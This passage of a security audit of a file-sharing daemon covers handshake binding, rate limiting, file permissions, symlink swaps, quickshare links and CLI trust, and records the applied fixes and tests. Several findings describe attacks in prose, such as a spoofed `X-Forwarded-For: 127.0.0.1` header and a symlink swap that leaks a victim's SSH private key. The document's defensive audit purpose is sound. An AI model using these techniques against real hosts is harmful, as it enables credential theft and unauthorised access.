# Code audit findings

Read-only audit of the whole repository, made on 2026-12-13 at commit `4312f779` (branch `dev`). Line numbers refer to that commit and will drift as fixes land. Java class names are unique in the repository, so Java files are given by class name only.

Nothing was built, run or tested during this first pass. Each of its findings (Areas 1-6) has a status:

- **Confirmed by code**: the scenario follows from reading the code.
- **Assumption**: plausible from the code, but it needs a reproduction or a measurement.

A second, read-only pass was made on 2026-12-21 at commit `043b37eb`, covering the tunnel and handshake protocol in more depth (a STRIDE table per message type), memory/CPU/RAM, dependencies, and a few items the first pass left unchecked. Unlike the first pass, it reproduced its strongest findings: a copy of the commit was built (`mvn -o -DskipTests package`) and run with the launchers' JVM limits (1 CPU, 256 MB heap) on a scratch home, port and without multicast. Its findings (Areas 8-14; there is no Area 7) use a finer-grained status:

- **Reproduced**: shown on the running daemon or CLI, or in a harness; the measurements are given.
- **Partly reproduced**: the decisive step was shown, and the rest follows from the code.
- **Confirmed by code**: follows from reading the code; not run.
- **Confirmed by version**: the bundled library version is in the affected range of a published advisory; not reproduced.

Every Area 8-14 finding also names the CWE, the access the attacker needs and what the attacker gains. The dependency versions were checked on 2026-12-21; the CVE identifiers quoted there were not independently re-verified against a live CVE database by the person running this audit, and should be checked before any upgrade is based on them alone.

Out of scope on purpose, in both passes: backward compatibility, data migrations and protocol versioning (see "No backward compatibility" in `CLAUDE.md`), and limitations that `CLAUDE.md` or `README.md` already document, such as the file encryption next to its seed being obfuscation, `/api/*` behind a Cloudflare Tunnel being protected by the token alone, the rate limiter as a fuse, whole-file store rewrites, unrestricted `conf/`, multicast addresses as hints, a relayed handshake response, a leaked or intercepted access key, and single-use links burned by previews.

## Tracker

Tick a finding when its fix lands. Open: critical 0, high 0, medium 2, low 8.

**High**

- [x] 8.1 PUT, PATCH and DELETE form bodies are read whole before any DropFile filter runs

**Medium**

- [x] 2.1 Rate-limit permits are taken before authentication and before the body is read
- [x] 3.1 `conf/` and store files get default permissions, and a per-file `chmod` is lost on the next write
- [x] 4.1 `download kill` and `kill-all` delete completed downloads, and through a stale entry a foreign file
- [ ] 9.1 A quickshare folder download holds the only carrier thread for minutes and keeps per-file state on the heap
- [x] 9.2 Zip entry names keep `..` segments from file names that contain backslashes (Linux, macOS)
- [x] 9.3 A transient write failure during archive generation can be swallowed, producing a silently incomplete archive
- [ ] 14.1 Tomcat 11.0.22 lacks fixes in the async-dispatch path that every peer request takes

**Low**

- [x] 1.1 The node-keys signature is not bound to the handshake
- [x] 1.2 A session switch breaks requests in flight and can trigger repeated renewals
- [x] 2.2 `X-Forwarded-For` bypasses the loopback check if forward headers get enabled
- [x] 2.3 Unauthenticated garbage requests are logged at ERROR with stack traces
- [x] 3.2 The chunk handler does not re-validate the shared file and follows symlinks
- [x] 3.3 No fsync before the atomic move; a zero-length store file is silently read as empty
- [x] 3.4 Quickshare serves the stored path without re-validating it and follows symlinks
- [x] 4.2 A HEAD request or a link-preview bot burns a single-use quickshare link
- [x] 4.3 `quickshare rm` and the TTL do not stop transfers in progress
- [x] 4.4 All chunks of a download are queued at once on a shared FIFO pool
- [x] 4.5 A transient write failure while saving a download chunk can be swallowed, defeating the per-chunk retry
- [ ] 5.1 The CLI does not authenticate the daemon
- [x] 5.2 Peer-supplied strings reach the terminal without control-character filtering
- [x] 5.3 Secrets are passed as command-line arguments
- [x] 6.1 A UDP datagram flood can starve HTTP handling
- [x] 6.2 The replay-protection map grows between purges
- [ ] 10.1 Parser error messages carry peer-controlled control characters to the terminal and the log
- [ ] 10.2 Addendum to 5.1: the CLI reads daemon responses without a size limit
- [ ] 11.1 The client holds each tunnel response in memory three times
- [ ] 12.1 Announcements broadcast a persistent node fingerprint on every Wi-Fi network
- [ ] 13.1 The launchers keep a JVM running after an `OutOfMemoryError`
- [ ] 13.2 The Docker image runs the daemon as root, without heap or CPU limits
- [ ] 14.2 Other dependencies are behind their fixed releases; none of those advisories applies

Missing negative tests have their own checklist under [Missing negative tests](#missing-negative-tests); tests for the second pass are under [Tests that would pin the second-pass fixes](#tests-that-would-pin-the-second-pass-fixes).

## Findings

### Area 1: crypto and protocol

#### 1.1 [low] The node-keys signature is not bound to the handshake

- **Where:** `HandshakeFacade.java:111-122` (server); `ApiHandshakeFacade.java:150-160` and `:215-217` (client).
- **Problem:** the node identity key signs only `{publicKey}`, with no request id, DH key or salt. The client verifies the signature with the public key taken from the same payload and stores that key as `remoteNodeKeys`. A `NodeKeys` blob is therefore a self-contained token that anyone who has received it once can replay.
- **Scenario:** peer M once connected to node X and kept X's `NodeKeys` blob. Victim V connects to M with an access key issued by M, and M puts X's blob into its handshake response. Then:
  - V shows X's node fingerprint for M;
  - `DiscoveryMulticastListener` accepts X's announcements as addresses of M;
  - on reconnect, `getAvailableHandshakeAddress` sends readiness requests with V's per-peer fingerprint to X's addresses.

  No keys are compromised, but the README claim that the node identity "signs the node keys in the handshake response" (`README.md:89`) gives no proof that the responding node holds that key.
- **Status:** fixed. The node keys payload now carries the server's per-peer RSA public key (which signs the whole response) and the client's DH public key from the request; the client rejects the response if either does not match. Covered by `HandshakeNodeKeysBindingTest`.
- **Fix (applied):** bind the node keys to the exchange with those two values. The request id is not needed: the per-peer RSA key already signs the response payload, and the client DH key is fresh for every handshake.

#### 1.2 [low] A session switch breaks requests in flight and can trigger repeated renewals

- **Where:** `HandshakeFacade.java:290-301`; `TunnelClientRefreshableSessionDecorator.java:89` and `:159`.
- **Problem:** the server keeps one session per fingerprint and replaces it on renewal. A request encrypted with the old key that arrives after the switch gets 404. The client then marks the session as suspect, with `failAt` set to the time the 404 arrived (`:89`).
- **Scenario:** a download runs 10 chunk threads, and one of them renews the session. Another thread's request, still encrypted with the old key, gets its 404 after the client has stored the new session. `failAt` is then later than the session update, so the check at `:159` starts another renewal, which breaks the requests of the remaining threads, and the cycle can repeat.
- **Status:** fixed. The mechanism is confirmed by code; how often it cascades was not measured. A session refresh is rare (once per `SESSION_TTL`, or after a restart or a network change) and the cascade fades after one or two extra handshakes, so the cost of the gap is small.
- **Tests:** `TunnelClientRefreshableSessionDecoratorTest` (20 tests: no refresh for a fresh session, refresh on TTL (both sides of the boundary) and on a session-id mismatch or a missing session, the later of `updated` and `systemUpdated`, one retry after a failure, a failure after the pre-send refresh refreshes again, a suspect session that stays suspect (also when an in-flight request succeeds), an interrupt on the first attempt and on the retry, refresh failures, a session switched while the address is resolved, unknown connection, ten threads refresh once, `purge`). The tests were reviewed with `/verify-tests`: every mutation of the dating logic is killed; the survivors left are equivalent (a stale suspect entry that is only leftover memory, and `remove(key, value)` against `remove(key)`, which differ only in a race). `stream_ShouldNotRefreshAgain_WhenARequestInFlightFailsAfterTheSessionWasSwitched` holds the first attempt on the wire while the session is switched, and `stream_ShouldNotRefreshAgain_WhenTheRetryInFlightFailsAfterTheSessionWasSwitched` does the same for the retry. Each fails when its `failAt` is taken with `Instant.now()` (a second refresh) and passes with the send time.
- **Fix (applied):** the decorator dates a failed request by the moment it was *sent*, not by the moment the error arrived. A request sent with the old keys that fails after another thread switched the session no longer looks newer than the session update, so it does not mark the new session as suspect. A session that is really broken is still caught: the retry after a refresh is dated after the update, so its failure keeps the suspicion.
- **Original suggestion (not applied):** keep the previous session on the server for a short grace period, or send the session id with each request.

### Area 2: HTTP surface and filters

#### 2.1 [medium] Rate-limit permits are taken before authentication and before the body is read

- **Where:** `GlobalRateLimitingFilter.java:67`. The body is read later, inside `WebAsyncTask` (`ServerHandshakeRestController.java:38`, `ServerTunnelRestController.java:44`).
- **Problem:** the filter takes a permit from a global semaphore (4 for the handshake endpoints, 20 for the tunnel, 20 for quickshare) as soon as a request arrives. The permit is released only when the async request completes, which for a stalled body means after `spring.mvc.async.request-timeout` (30 s).
- **Scenario:** an attacker opens 4 connections to `POST /s/h/r` with `Content-Length: 100000` and sends no body. All 4 handshake permits stay taken for about 30 s, and legitimate `/s/h`, `/s/h/s` and `/s/h/r` requests get 429. Repeating this every 30 s keeps pairing and session renewal down. 20 such connections to `/s/t` return 429 for the whole tunnel, for every peer. Anyone who can reach the port can do this, including from the internet when the port is exposed or behind a Cloudflare Tunnel. With `server.tomcat.max-connections=80` the attacker can also exhaust the port itself, and then the local CLI cannot connect either.
- **Status:** closed by documentation. The limiter is a fuse that keeps one CPU from being overloaded by honest bursts; it counts every request on purpose, and deliberate overload is accepted (`specs/rate-limiter-is-a-fuse.md`, README "Security model and limitations").
- **Original suggestion (not applied):** add per-IP limits, and read and validate the body with a short timeout before taking a shared permit. Per-IP limits do not work behind a Cloudflare Tunnel, where every request comes from loopback.

#### 2.2 [low] `X-Forwarded-For` bypasses the loopback check if forward headers get enabled

- **Where:** `GlobalOncePerRequestFilter.java:120-131`. `server.forward-headers-strategy` is not set in `application.properties`.
- **Problem:** the loopback check trusts `getRemoteAddr()`. Spring Boot enables Tomcat's `RemoteIpValve` on its own when it detects a cloud platform (for example Kubernetes, from `KUBERNETES_SERVICE_HOST` and `KUBERNETES_SERVICE_PORT`), and a user can enable it in `conf/`. The valve trusts `X-Forwarded-For` from internal addresses (10/8, 172.16/12, 192.168/16 and others) and rewrites the remote address.
- **Scenario:** with the valve on, a LAN client sends `X-Forwarded-For: 127.0.0.1` to `/api/*`, and `isLoopback` returns true. Only the token is left, which contradicts the README ("The check is built in and cannot be configured", `README.md:99-100`).
- **Status:** fixed. `application.properties` sets `server.forward-headers-strategy=none`, so Spring Boot does not enable `RemoteIpValve` on its own. The strategy can still be changed in `conf/dropfile-daemon.application.properties`; that is a deliberate act of the operator. `ForwardHeadersDisabledIntegrationTest` starts the daemon with Kubernetes enforced as the cloud platform (`spring.main.cloud-platform=kubernetes`) and checks that Tomcat has no `RemoteIpValve`; `ForwardHeadersUnsetIntegrationTest` is its control case: with the property empty, the valve is installed. Removing the property from `application.properties` makes the first test fail. The tests do not send a request with `X-Forwarded-For`: they check the valve, not the response.
- **Fix (applied):** the property set explicitly, pinned by the two tests.

#### 2.3 [low] Unauthenticated garbage requests are logged at ERROR with stack traces

- **Where:** `GlobalControllerExceptionHandler.java:45`; `dropfile-daemon/src/main/resources/logback-spring.xml:14-21` (rotation at 10 MB with one backup).
- **Problem:** every exception, including those caused by unauthenticated peer-plane requests, is logged at ERROR with a full stack trace.
- **Scenario:** a stream of invalid `POST /s/h` requests rotates every earlier entry out of the logs within seconds, including traces of the attacker's earlier actions, and keeps the disk busy.
- **Status:** fixed in part. `GlobalControllerExceptionHandler.exception` logs a failure of a request that carries a valid CLI token at ERROR with the stack trace, as before. Every other failure (the peer plane and unauthenticated requests) is logged at WARN with the message only, and the stack trace goes to DEBUG. The rotation window (10 MB, one backup) is unchanged, so a flood of requests still rotates the log, only with shorter lines.
- **Fix (applied):** the log level and the stack trace depend on whether the request is an authenticated CLI call. A larger rotation window was not changed.

### Area 3: stores and files

#### 3.1 [medium] `conf/` and store files get default permissions, and a per-file `chmod` is lost on the next write

- **Where:** `DirectoriesProviderApplicationInitializationPhase.java:26`; `FileProviderApplicationInitializationPhase.java:28-30`; `FileSystemOperations.java:111` (temporary file) and `:79` (move over the old file).
- **Problem:** directories and files are created with `Files.createDirectories` and `Files.createFile` without attributes, so they get the process umask or the ACL inherited from the parent. Every store write creates a new temporary file with default permissions and moves it over the old one, so `chmod 600` on a single file disappears with the next write: `.daemon.bin` is rewritten on every start, `.trustin.bin` and `.trustout.bin` on every pairing. The README advice "Protect it with normal file permissions" (`README.md:122`) works only if the directory itself is restricted.
- **Scenario:** a multi-user Linux host with umask 022, and the bundle unpacked into `/opt/dropfile` or into a 0755 home directory. `conf/` gets 0755 and the files 0644. User B reads `.installation.json` and `.daemon.bin`, derives the key, decrypts the token and calls `http://127.0.0.1:18181/api/...`; the loopback check passes because B is on the same host. B then creates a quickshare for user A's files and downloads them through `/s/qs/{id}` with A's permissions. On Windows, a bundle unpacked into `C:\dropfile` inherits Modify for Authenticated Users from `C:\`, so other users can also write to `conf/`, for example replace `download.entries.json`: the daemon deletes the `temporaryFile` paths listed there at startup.
- **Not the documented limitation:** the known limitation is that the encryption of files in `conf/` is obfuscation. This finding is that the code makes the directory readable to other users by default and undoes per-file protection.
- **Status:** closed as accepted by design (CWE-276). The permission handling is confirmed by code, and exploitation needs a multi-user machine and a path other users can reach. The maintainer chose not to fix it: the project is "copy the folder and run", and its threat model excludes an attacker with access to the operating system, who already has the user's files. The reasons, the possible fix and the classification are in `README.md`, "Accepted by design".
- **Original suggestion (not applied):** create `conf/` with 0700, and files and temporary files with 0600 (`PosixFilePermissions.asFileAttribute`); on Windows, set an owner-only ACL. Warn at startup when the directory is accessible to the group or to others. It works only on POSIX file systems, and the effect on inherited ACL entries on Windows was not verified. The alternative named in the README is to keep the seed in the secret store of the OS.

#### 3.2 [low] The chunk handler does not re-validate the shared file and follows symlinks

- **Where:** `ShareDownloadChunkStreamCommandHandler.java:41-68`. For comparison, `ShareLsCommandHandler.java:45` filters entries through `ApiShareFileHelper.isAccessible`.
- **Problem:** the handler takes `resourceRealPath` and `size` from the store and opens the file with `fileHelper.readStream`, that is `FileChannel.open`, which follows symlinks. It neither calls `isAccessible` (size and mtime) nor checks that the path still points to the same file (inode). It also does not notice when the file is shorter than the recorded size.
- **Scenario:** user V shares `/srv/team/shared/report.pdf` from a group-writable directory. Group member M, whose node V trusts, replaces the file with a symlink to `/home/V/.ssh/id_ed25519` and requests chunks by the id it already knows. V's daemon, running as V, reads the key and returns it. A harmless variant: the file is edited after it was shared, and the peer receives the new content; an honest client then fails on the final SHA-256 check, after the traffic is spent.
- **Status:** fixed. The handler calls `ApiShareFileHelper.isAccessible` for every chunk. `isAccessible` reads the size and the modification time of the path itself with `NOFOLLOW_LINKS` and requires a regular file, so a file replaced by a link is rejected whatever its target is. `FileHelper.readStream` opens the file with `NOFOLLOW_LINKS` too, which closes the gap between the check and the open for that case. Covered by `ApiShareFileHelperTest`, `ShareDownloadChunkStreamCommandHandlerTest` and `SymbolicLinkReplacementTest`, which holds every test that needs a symbolic link; those tests are skipped where the link cannot be created (Windows without Developer Mode or elevation). The attack needed local write access to the directory of the shared file. Reproduced by hand in a two-user Docker setup (Linux users V and M in a shared group-writable directory, no sticky bit) with a symlink that matched the shared file's own size and modification time, so the size/mtime check alone would have passed it: on the unfixed build, the peer's chunked download completed and its own final digest log line showed the actual SHA-256 of V's unrelated file, proving the content had already crossed the tunnel; `browse ls` still listed the forged entry as accessible. On the fixed build the forged entry disappeared from `browse ls` as soon as the file was replaced, and the download was refused outright with no chunk read. A symlink whose target had a different size or modification time was already rejected before this fix, confirming that size/mtime alone covers that case.
- **Left as it is:** `NOFOLLOW_LINKS` looks at the last path component only. If a directory above the shared file is replaced by a link, the check passes only for a file with the same name, the same size and the same modification time in the new place, that is, a copy of the shared file. The measured cost of the checks is about 3.5 s per 100 GB (204 800 chunks of 512 KB), `toRealPath()` on every chunk would add about 79 s on Windows, so it was not used. `fileKey()` was not used either: it is `null` on Windows.
- **Fix (applied):** `isAccessible` for every chunk (one `readAttributes` with `NOFOLLOW_LINKS`) and `NOFOLLOW_LINKS` in `FileHelper.readStream`.

#### 3.3 [low] No fsync before the atomic move; a zero-length store file is silently read as empty

- **Where:** `FileSystemOperations.java:78-81` (the temporary file is written through `FileHelper.outputStreamConsumer` without `force()`, then moved with `ATOMIC_MOVE`); `FileSystemOperations.java:47` (`size == 0` throws `NoContentFoundException`); `FileKeyValueStore.java:280-281` (turns that into an empty map); `InstallationSeedBootstrapStoreInitializationProcedure.java:22-26` (generates a new seed when none is read).
- **Scenario:** power is lost shortly after a pairing. On file systems without the "rename over an existing file" heuristic (XFS, f2fs on Android/Termux), `.trustin.bin` can end up zero-length. After the restart all trust relationships silently disappear, with no error. If `.installation.json` ends up empty (the window is the first start), the daemon generates a new seed; the `.bin` files written with the old seed then fail to decrypt, and the daemon does not start until they are deleted by hand.
- **Status:** fixed. `FileHelper.outputStreamConsumer` calls `FileChannel.force(true)` on the temporary file before `FileSystemOperations.write` moves it, so after a power loss the destination holds either the old content or the complete new content. The directory is not synced: a lost rename leaves the old file, which is a valid state. A zero-length store file is still read as an empty store; with the fsync it can only come from a manual edit, and files are edited with the daemon stopped, at the user's own risk. The cost was not measured here; an earlier benchmark estimated 2 to 4 ms per write.
- **Fix (applied):** `FileChannel.force(true)` on the temporary file before the atomic move.

#### 3.4 [low] Quickshare serves the stored path without re-validating it and follows symlinks

- **Where:** `ServerQuickShareRestController.java:78`, `:95`, `:123`, `:151`, `:175`, `:198`, `:222` (every branch reads `quickShare.resourceRealPath()` as it is stored); `ApiQuickShareFacade.java:51-69` (the path is resolved and checked only in `add`); `StreamingArchiveService.java:57` (`Files.isRegularFile` follows links) and `:202-232` (`getPublishableFiles`, `validateFileBeforeTransfer`); the `QuickShare` record holds no size and no modification time.
- **Problem:** the same class as 3.2. A link is validated once, at `quickshare add` (regular file or directory, `validateSensitiveDaemonPath`), and the stored real path is trusted afterwards.
  - **Single file:** nothing is checked when the link is opened. The file may have been replaced by a symlink, and `Files.isRegularFile` is true for a link to a regular file. There is no size or mtime to compare with, so `ApiShareFileHelper.isAccessible` cannot be used as it is.
  - **Directory:** the archive code is protected against links inside the directory (attributes are read with `NOFOLLOW_LINKS`, only regular files are taken, and every file must stay under the real source directory and outside the sensitive daemon paths). The root is not protected: `writeDirectoryToZip4j` calls `sourceDir.toRealPath()`, so if the shared directory itself became a symlink, the "inside the directory" check is made against the new target, and `isSensitiveDaemonPath` rejects only the daemon's own paths, not for example `~/.ssh`.
- **Scenario:** user V runs `quickshare add /srv/team/shared/report.pdf` and sends the link to M, who can write to `/srv/team/shared`. M replaces `report.pdf` with a symlink to `/home/V/.ssh/id_ed25519` (or to V's `conf/.daemon.bin`, which `add` would have refused), then opens the link. V's daemon, running as V, streams the target. Unlike 3.2, M does not have to be a trusted peer: the holder of the link is enough, and the link lives for 10 minutes. For a directory, M replaces `/srv/team/shared/docs` with a symlink to another directory before the download.
- **Status:** confirmed by code and reproduced for the single-file case: in the same two-user Docker setup as 3.2, `quickshare add --secure false` on `report.pdf`, then replacing it with a symlink to an unrelated file of V's while the link was still active, made a plain `GET` on the still-active link return that unrelated file's exact bytes (verified by SHA-256; a control download before the swap returned the original content). Unlike 3.2, no symlink-target property defeats this: quickshare stores no size or modification time to compare against. The directory-root case was not reproduced. The attack needs local write access next to the shared path, as in 3.2 and under the same threat model: another local user on the machine, or anyone holding the link while such a user can still reach the path.
- **Fix (applied):** `ServerQuickShareRestController.download` calls `SafePathResolverHelper.validateStoredRealPath` after the link is looked up and before the file is opened. When the check fails, the request throws and the peer gets the usual 404. A single-use link is already consumed at that point (the consuming update comes first), a multi-use link is not changed. The stored real path must still be its own `toRealPath()`, so no link was put in the file or in a directory above it, and it must still be outside the sensitive daemon paths; the stored kind (file or directory) must still match. `StreamingArchiveService.writeDirectoryToZip4j` also requires the directory root to be its own real path. The size and the modification time are not stored on purpose: a shared file may be edited and the link should serve the new content. The check runs once per download, so the cost of `toRealPath()` does not matter here.
- **Left as it is:** a link that was legitimately moved after `add` (a parent directory renamed to a link, a bind mount that changes the real path) is rejected; the link lives 10 minutes, and the owner creates a new one. A short window between the check and the open remains for a swap of a directory above the file, because the stream code opens the path as it is; for a file replaced by a link the window is the same as in 3.2.
- **Verified:** the same two-user Docker setup as in 3.2, on the fixed Linux build: a control download of the link before the swap returned the shared file, and after `report.pdf` was replaced by a symlink to V's unrelated file the same link answered 404 with an empty body. The Linux build ran all 300 daemon tests with none skipped, including the symlink tests that are skipped on Windows. The directory-root case is covered by unit tests only, not by a live reproduction.
- **Tests:** `SafePathResolverTest` (`validateStoredRealPath_*`), `ServerQuickShareRestControllerPathTest` (a download whose path fails the check throws; a single-use link is expired afterwards) and `StreamingArchiveServiceRootTest`. The cases that replace a file or a directory with a symbolic link are in `SymbolicLinkReplacementTest`, and are skipped where the link cannot be created.

### Area 4: downloads and quickshare

#### 4.1 [medium] `download kill` and `kill-all` delete completed downloads, and through a stale entry a foreign file

- **Where:** `FileDownloadOrchestrator.java:242-262` (`killAll` collects every key in the store, COMPLETED included), `:204-240` (`kill`), `:264-288` (`deleteFilesBatch` calls `Files.deleteIfExists` on `destinationFile`). When the audit was written, the CLI described the command as "Kill(stop and remove) all download processes" (`DownloadKillAllCommand.java:12`), and the README said nothing about deleting files; both are fixed now (see Status). Both commands ask for confirmation, but the prompt says only "Operation requires confirmation" (`AbstractCommandHttpHandler.java:169`) and does not mention files.
- **Scenario A:** `downloads/` holds 30 files from completed downloads. The user wants to cancel one running download and runs `dropf connections download kill-all`. All 30 files are deleted permanently; there is no trash.
- **Scenario B:** operation A downloaded `report.pdf` (COMPLETED). The user deleted the file and later downloaded a new version with the same name (operation B), or put a file of their own there. `download kill A`, run to clean up the history, deletes the current `report.pdf`, which has nothing to do with operation A.
- **Status:** closed by documentation. The behavior is intended: a download cannot be resumed, and `kill` is the only way to clear the history, so it removes the entry and the file together, completed or not. The README and the command descriptions now say so (`specs/download-kill-removes-files.md`).
- **Original suggestion (not applied):** for COMPLETED entries remove only the history entry, and delete files only with an explicit flag such as `--delete-files`. Before deleting, check that the file at the path is the same one (size, mtime or the hash from the entry).

#### 4.2 [low] A HEAD request or a link-preview bot burns a single-use quickshare link

- **Where:** `ServerQuickShareRestController.java:42-61`. The handler is a `@GetMapping`, and Spring MVC also routes HEAD to such handlers. `quickShareStore.update` marks the link `expired` before streaming starts.
- **Scenario:** the link is sent through a messenger or by e-mail. A link scanner sends `HEAD /s/qs/{id}`: the handler runs in full (the file is read, compressed and encrypted, and the body is discarded), the link is marked as used, and the recipient gets 404. If the scanner sends GET and the link was created with `--secure false`, the scanner also receives the file content.
- **Status:** closed by documentation. Confirmed by code and by documented Spring MVC behavior; not reproduced. Handling `HEAD` separately would stop only the scanners that use `HEAD`: previews that send `GET` look the same as a person, so there is no stable fix. The README ("Quickshare", defaults) now warns that anything that opens a single-use link first uses it up and advises a multi-use link for such channels.
- **Original suggestion (not applied):** handle HEAD explicitly (405, or headers only without consuming the link). Warn in the README that messenger previews consume single-use links (done).

#### 4.3 [low] `quickshare rm` and the TTL do not stop transfers in progress

- **Where:** `ServerQuickShareRestController.java:44-63`: the handler takes a snapshot of the entry, and the streaming code (`:91-240`) never checks the store again. The `WebAsyncTask` timeout is `dropfile.daemon.quickshare.async.request-timeout` (24 h), and the quickshare permit in `GlobalRateLimitingFilter` (20 in total) is held all that time.
- **Scenario 1:** a multi-use link to a folder went to a group chat. The owner realizes it is the wrong folder and runs `quickshare rm`. Downloads that already started run to the end.
- **Scenario 2:** someone with a multi-use link opens 20 slowly reading connections within the 10-minute TTL. Every other quickshare download on the node then gets 429 for up to 24 hours.
- **Status:** closed by documentation. The snapshot and the timeout are confirmed by code. Scenario 1 was reproduced on the unchanged build: with a 300 MiB insecure link read at 3 MiB/s, `quickshare rm` answered "Processed" after 5 seconds, and the download still ran for 93 more seconds and delivered the whole file. A fix (a registry of transfer threads that `rm` interrupts) was written and dropped: only someone who already holds the link can gain from the gap, and they could have downloaded the file before the `rm` anyway, so the benefit does not justify a new piece of shared state. The README ("Quickshare") now says that the 10 minutes are the lifetime of the link and not of a download, and that `rm` and `rm-all` do not stop a download that has started; stopping the daemon does. Scenario 2 (slow readers holding permits) is accepted as deliberate overload (`specs/rate-limiter-is-a-fuse.md`).
- **Original suggestion (not applied):** keep a registry of active transfers and close their streams on `rm`. Shorten the timeout or enforce a minimum transfer rate. Add a per-IP quickshare limit.

#### 4.4 [low] All chunks of a download are queued at once on a shared FIFO pool

- **Where:** `SingleRunDownloadProcedure.java:200-212` (the chunk tasks are created lazily by index) and `ConcurrentTaskService.java:52-123` (one shared pool of 10 threads, with at most a window of tasks per download in it). The lazy chunk list is in `FileManifestService.java:58-77`.
- **Scenario (confirmed by code):** the user starts downloading a large file and then a small one. The small file's chunks wait behind every chunk of the large file, and the small file sits in DOWNLOADING at 0 % for hours.
- **Scenario (assumption, an estimate without measurement):** a 100 GB file with 512 KB chunks is 204,800 tasks of about 260 bytes, roughly 50 MB of heap per download. With up to 10 active downloads and the default 256 MB heap, 4–5 such downloads at once end in `OutOfMemoryError`.
- **Status:** fixed. A download keeps at most `thread-size` of its own tasks in the shared pool and submits the next one when one ends, so the downloads share the pool threads. The tasks are created lazily from an index, so a download no longer holds one object per chunk. The memory figure above is still an estimate: the heap was not measured before or after. See `specs/download-chunk-window.md`.
- **Fix (applied):** a bounded window of tasks per download, equal to the pool size, instead of N workers per download: the workers would hold the shared pool threads for the whole file and the order of the queue would stay the same.

#### 4.5 [low] A transient write failure while saving a download chunk can be swallowed, defeating the per-chunk retry

- **Where:** `FileHelper.write(FileChannel, InputStream, long, long)` (`FileHelper.java:53-75`), called from `SingleRunDownloadProcedure.handleSingleChunk` (`SingleRunDownloadProcedure.java:215-235`), which writes one downloaded chunk to the local destination file via `fileChannel.transferFrom(readableByteChannel, offset, remaining)`.
- **Problem:** the same JDK behavior as 9.3, mirrored on the receive side. `sun.nio.ch.FileChannelImpl.transferFromArbitraryChannel` (`FileChannelImpl.java:1083-1112`) accumulates `tw` across its internal loop and, in its catch block (`:1107-1111`), does `if (tw > 0) return tw; throw x;` -- the same swallow pattern as `transferToArbitraryChannel` in 9.3, just with the source and destination reversed: here `src.read(bb)` (`:1095`) pulls from the arbitrary `ReadableByteChannel` (our decrypted chunk stream) and `write(bb, pos)` (`:1099`) writes to `this` `FileChannel` (our own local file, the trusted side this time).
  - Confirmed by reading `HttpTunnelClient.getInputStreamResponse` (`:158-188`): `cryptoTunnel.decrypt(in, ...)` reads the whole HTTP response and decrypts it into a `byte[]` *before* `fileHelper.write` is ever called, so by the time `transferFrom` runs, the source is already fully materialized in memory (plus an optional decompression stream over that in-memory array). A network hiccup therefore cannot manifest inside `transferFrom` itself; the only realistic failure point there is the destination file write (`write(bb, pos)`), transiently (for example a brief antivirus/indexer lock on the destination file).
  - If that write throws after at least one earlier internal sub-transfer in the same `transferFrom` call already succeeded (`tw > 0`), the bytes already pulled out of the in-memory source for the failing write are gone (the source stream has moved past them and cannot be re-read), while they were never written to the file. The swallow hides this: `FileHelper.write`'s own loop (`:61-73`) sees a positive `transferred` count, advances `offset`/`remaining`, and calls `transferFrom` again for the rest -- so the destination file silently ends up short exactly the lost span of bytes, with no exception at any point.
- **Scenario:** `SingleRunDownloadProcedure.handleSingleChunk` wraps the whole `fileHelper.write` call in `RetryExecutor` (`:216-235`) specifically to retry a chunk end-to-end (re-fetch and rewrite it in full) on a transient failure. That mechanism only runs if `fileHelper.write` throws; the JDK-level swallow makes the call return normally instead, so the retry logic built for exactly this situation never engages.
- **Access needed:** none; like 9.3 this is a reliability/data-integrity finding, not an attack -- it needs only a transient local I/O hiccup during an otherwise ordinary download.
- **Impact:** mitigated by `SingleRunDownloadProcedure.totalDigestHandler` (`:237-248`), which hashes the complete downloaded file with SHA-256 and compares it to `manifest.hash()` after all chunks finish. A lost span of bytes from this bug is virtually certain to produce a hash mismatch, which throws `SecurityException("Total digest mismatch...")` rather than silently accepting the corrupted file -- unlike 9.3's archive output, which DropFile itself never re-verifies end to end. The practical effect here is a spurious, security-sounding hard failure of the whole download on an ordinary transient disk hiccup, not silent acceptance of a corrupted file. Separately: `FileHelper.transferTo`/`write` are a shared utility, and the same swallow would carry the same risk for any future caller regardless of how sensitive the data it writes is; today's two callers (this one, and 9.3's `StreamingArchiveService`) are the only uses, and neither writes key material -- `.daemon.bin`/`.node.identity.bin`/`.trustin.bin`/`.trustout.bin` go through `FileHelper.outputStreamConsumer` (`FileHelper.java:108-118`), which uses `Channels.newOutputStream(channel)` and a direct callback, never `FileChannel.transferTo`/`transferFrom`, so key material is not affected by this bug.
- **CWE:** CWE-252 (unchecked return value) / CWE-391 (unchecked error condition), same family as 9.3.
- **Status:** fixed (2027-01-02). `FileHelper.write` no longer calls `FileChannel.transferFrom`: it copies through its own buffer loop with `FileChannel.write`, so a write failure propagates and `RetryExecutor` retries the chunk. Covered by `FileHelperTest.write_ShouldPropagateAWriteFailure_AfterPartialProgress`. Before the fix the finding was confirmed by code reading only (the JDK source for `transferFromArbitraryChannel`), not reproduced with a harness.
- **Fix direction:** shared with 9.3 -- stop `FileHelper.transferTo` and `FileHelper.write` from calling `FileChannel.transferTo`/`transferFrom` at all, and replace both with a manual buffered `FileChannel.read(ByteBuffer)`/`OutputStream.write(...)` loop. This keeps the only interruption behavior that was ever genuine (`FileChannel`'s own read-side `InterruptibleChannel` semantics; the JDK's own source labels the write-side `Channels.newChannel` wrapper `// Not really interruptible`, and the project's own `InterruptibleOutputStream` already provides the real write-side interruption independently of NIO) while removing the swallow-prone JDK call from the class for every current and future caller, rather than patching each call site separately.

### Area 5: CLI

#### 5.1 [low] The CLI does not authenticate the daemon

- **Where:** `DaemonClient.java:278-299`: requests with the Bearer token go to `127.0.0.1:18181`, and nothing checks who answers. `DaemonStartCommand.java:32-33` and `:85-88` (`isDaemonReachable`): any 200 response to `GET /api/daemon/ping` counts as "Daemon is already running", and the real daemon is not started.
- **Scenario:** a multi-user host. User A's daemon has shut itself down after 30 minutes of inactivity. User B binds `127.0.0.1:18181` with a server that answers 200 to everything. A runs `dropf daemon start` and sees "Daemon is already running". A then runs `dropf connections connect 203.0.113.5:18181 --secret abcd-efgh-jkmn`, and the access key goes to B. Within the key's 10 minutes B pairs with the remote node in A's place and gets access to its shares. B also sees the paths A passes to `share add` and `quickshare add`. The attack works even with a correctly restricted `conf/`, so it does not depend on 3.1.
